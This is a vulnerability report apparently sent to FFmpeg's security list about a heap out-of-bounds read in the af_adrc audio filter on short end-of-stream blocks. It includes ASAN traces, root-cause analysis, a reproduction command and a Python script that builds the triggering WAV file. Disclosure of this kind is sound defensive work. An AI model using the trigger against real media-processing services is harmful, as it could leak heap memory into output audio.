# FFmpeg af_adrc EOF short-block heap-buffer-overflow read (initial report)

**Date:** 2026-11-17
**Target:** FFmpeg `libavfilter/af_adrc.c`, upstream `FFmpeg/FFmpeg` master
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Initial report. The same filter is analysed in more detail in `20_FFmpeg_drc_channel`, which supersedes this one.

---

Subject: [security] libavfilter/af_adrc: heap-buffer-overflow (OOB read) on the final short block of an audio stream

To: ffmpeg-security@ffmpeg.org
Attachments: adrc_eof_oob_read_poc.wav (176,444 bytes), adrc_fuzzer_min_518b.bin (518 bytes)

---

## 1. Human reviewer

Xinyu.Su (xinyu.su@zut.edu.cn)

## 2. Human contributor who found the issue

Xinyu.Su, Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)

Found through a locally-run coverage-guided fuzzing campaign on libavfilter audio filters
(libFuzzer + ASAN/UBSAN harness built against FFmpeg 8.0.git); manually triaged,
root-caused and reproduced end-to-end with an unmodified ffmpeg binary.

## 3. Reproducible testcases

### 3a. End-to-end, unmodified ffmpeg binary (attachment: adrc_eof_oob_read_poc.wav)

```
ffmpeg -i adrc_eof_oob_read_poc.wav -af adrc -f wav out.wav
```

Default filter options. The input is a 1-second 44.1 kHz stereo PCM s16 WAV.
44100 % 64 = 4, so the final block delivered by the EOF path has 4 samples,
smaller than the filter's overlap of 64. Any input whose total sample count is not
a multiple of 64 at sample rates <= 50 kHz (overlap = fft_size/4 = 64; 128 for
> 50 kHz; 256 for > 100 kHz) reaches the same condition.

ASAN output (unmodified binary, ASAN build):

```
==2766321==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 256 at 0x511000083ee0 thread T5
    #0 __asan_memcpy
    #1 (in drc_channel, unsymbolized CLI build)
0x511000083ee0 is located 0 bytes after 160-byte region [0x511000083e40,0x511000083ee0)
allocated by thread T2 (af#0:0) ... frame pool allocation
```

The 160-byte region is the last input frame's plane buffer (40 samples x 4 bytes);
the memcpy reads 256 bytes (64 samples = s->overlap) from it.

### 3b. Minimal fuzzer input (attachment: adrc_fuzzer_min_518b.bin)

Harness: a libFuzzer target that pushes 6-byte-header-controlled audio frames into
`buffer` -> `adrc` -> `abuffersink` (string-parsed graph, auto-inserted conversion
filters, default filter options). Header bytes: sample_rate=44100, fmt=s16,
layout=stereo, 2 frames of 64 samples.

ASAN output (symbolized, tools/target_avaudio_fuzzer):

```
==2126850==ERROR: AddressSanitizer: heap-buffer-overflow
READ of size 256 at 0x5110000018a0 thread T0
    #0 __asan_memcpy
    #1 drc_channel libavfilter/af_adrc.c:331:5
    #2 drc_channels libavfilter/af_adrc.c:356:9
    #3 default_execute libavfilter/avfilter.c:703:17
    #4 filter_frame libavfilter/af_adrc.c:381:5
    #5 activate libavfilter/af_adrc.c:418:16
    #6 ff_filter_activate libavfilter/avfilter.c:1468:26
    #7 get_frame_internal libavfilter/buffersink.c:122:19
0x5110000018a0 is located 0 bytes after 160-byte region [0x511000001800,0x5110000018a0)
allocated by thread T0 here:
    av_malloc libavutil/mem.c:207:9
    av_buffer_alloc libavutil/buffer.c:83:12
    av_buffer_allocz libavutil/buffer.c:96:24
    pool_alloc_buffer libavutil/buffer.c:375:26
    av_buffer_pool_get libavutil/buffer.c:421:15
    ff_frame_pool_get libavutil/framepool.c:190:29
```

The crash reproduces deterministically with both attachments.

## 4. Source code identification

FFmpeg 8.0.git, commit 5d5a38a7 (2026-10-29 master snapshot).
ASAN build: clang, `--toolchain=clang-asan-ubsan-fuzz`, Linux x86-64.

## 5. Line-numbered backtrace

See section 3b (symbolized, all frames with file:line).
Key frames: `drc_channel libavfilter/af_adrc.c:331` (OOB read site, memcpy),
`drc_channels libavfilter/af_adrc.c:356`, `filter_frame libavfilter/af_adrc.c:381`,
`activate libavfilter/af_adrc.c:418`.

## 6. Verified analysis (root cause)

- `activate()` (libavfilter/af_adrc.c:409) requests exactly `s->overlap` samples:
  `ff_inlink_consume_samples(inlink, s->overlap, s->overlap, &in)`.
- At end of stream, `ff_inlink_consume_samples()` lowers the minimum to the number
  of queued samples (`min = FFMIN(min, queued)` when the link has status_in), so the
  final frame can have `in->nb_samples < s->overlap` (e.g. 4 samples, 160-byte plane).
- `drc_channel()` (libavfilter/af_adrc.c:331) unconditionally copies `s->overlap`
  samples from the input frame plane:
  `memcpy(in_buffer, src, sizeof(*in_buffer) * s->overlap);`
  with no check against `in->nb_samples`, reading up to
  `(s->overlap - in->nb_samples) * 4` bytes past the end of the plane buffer.
- Consequence: out-of-bounds read adjacent to a frame-pool allocation. The out-of-bounds
  samples are copied into the internal `in_buffer`, fed through the STFT processing
  chain (`apply_window`, `tx_fn`, envelope/factor computation) and influence the
  filter's output audio samples, so adjacent heap contents can be mixed into the
  decoded output audio of the transcoding process.

This is the same EOF short-block defect class previously reported for af_anlmdn
(issue #25752); af_adrc shares the fixed-block consumption pattern and exhibits the
same unguarded copy.

## 7. Introducing commit

Not determined. af_adrc.c has had no commits in the last 20 months other than an
unrelated refactor (ff_slice_pos), so the defect dates back to the filter's
introduction of the overlap/EOF handling.

## 8. Script that generated the input file

```python
import struct, random
sr = 44100            # 44100 % 64 = 4 -> final EOF block has 4 samples
n  = sr * 1           # 1 second, stereo, s16
random.seed(9)
data = bytes(random.getrandbits(8) for _ in range(n * 4))
hdr  = (b"RIFF" + struct.pack("<I", 36 + len(data)) + b"WAVEfmt "
        + struct.pack("<IHHIIHH", 16, 1, 2, sr, sr * 4, 4, 16)
        + b"data" + struct.pack("<I", len(data)))
open("adrc_eof_oob_read_poc.wav", "wb").write(hdr + data)
```

The minimal fuzzer input is the raw artifact produced by the campaign
(6-byte header + payload, not a media file), attached as `adrc_fuzzer_min_518b.bin`.

## 9. Fix

Not included. (Per project policy; happy to review any proposed patch.)

## 10. Related identifiers

None yet (no CVE, no prior ticket). Duplication check performed on 2026-11-17:
no open or closed issue on code.ffmpeg.org mentions af_adrc; the 4 libavfilter
commits pushed to master since 2026-10-25 (fftdnoiz, af_surround, af_dynaudnorm,
af_asetnsamples) do not touch af_adrc; `git log` on libavfilter/af_adrc.c shows no
related fix.

Proposed classification: CWE-125 (Out-of-bounds Read).
Suggested CVSS v3.1 base score: 5.3 (Medium) —
AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N.

## Verification environment

- Debian Linux x86-64, clang ASAN+UBSAN+libFuzzer build
- Verified end-to-end with the unmodified `ffmpeg` CLI binary (built with
  `--toolchain=clang-asan-ubsan-fuzz`), command line in section 3a
- Verified deterministic reproduction of both attachments (5+ consecutive runs)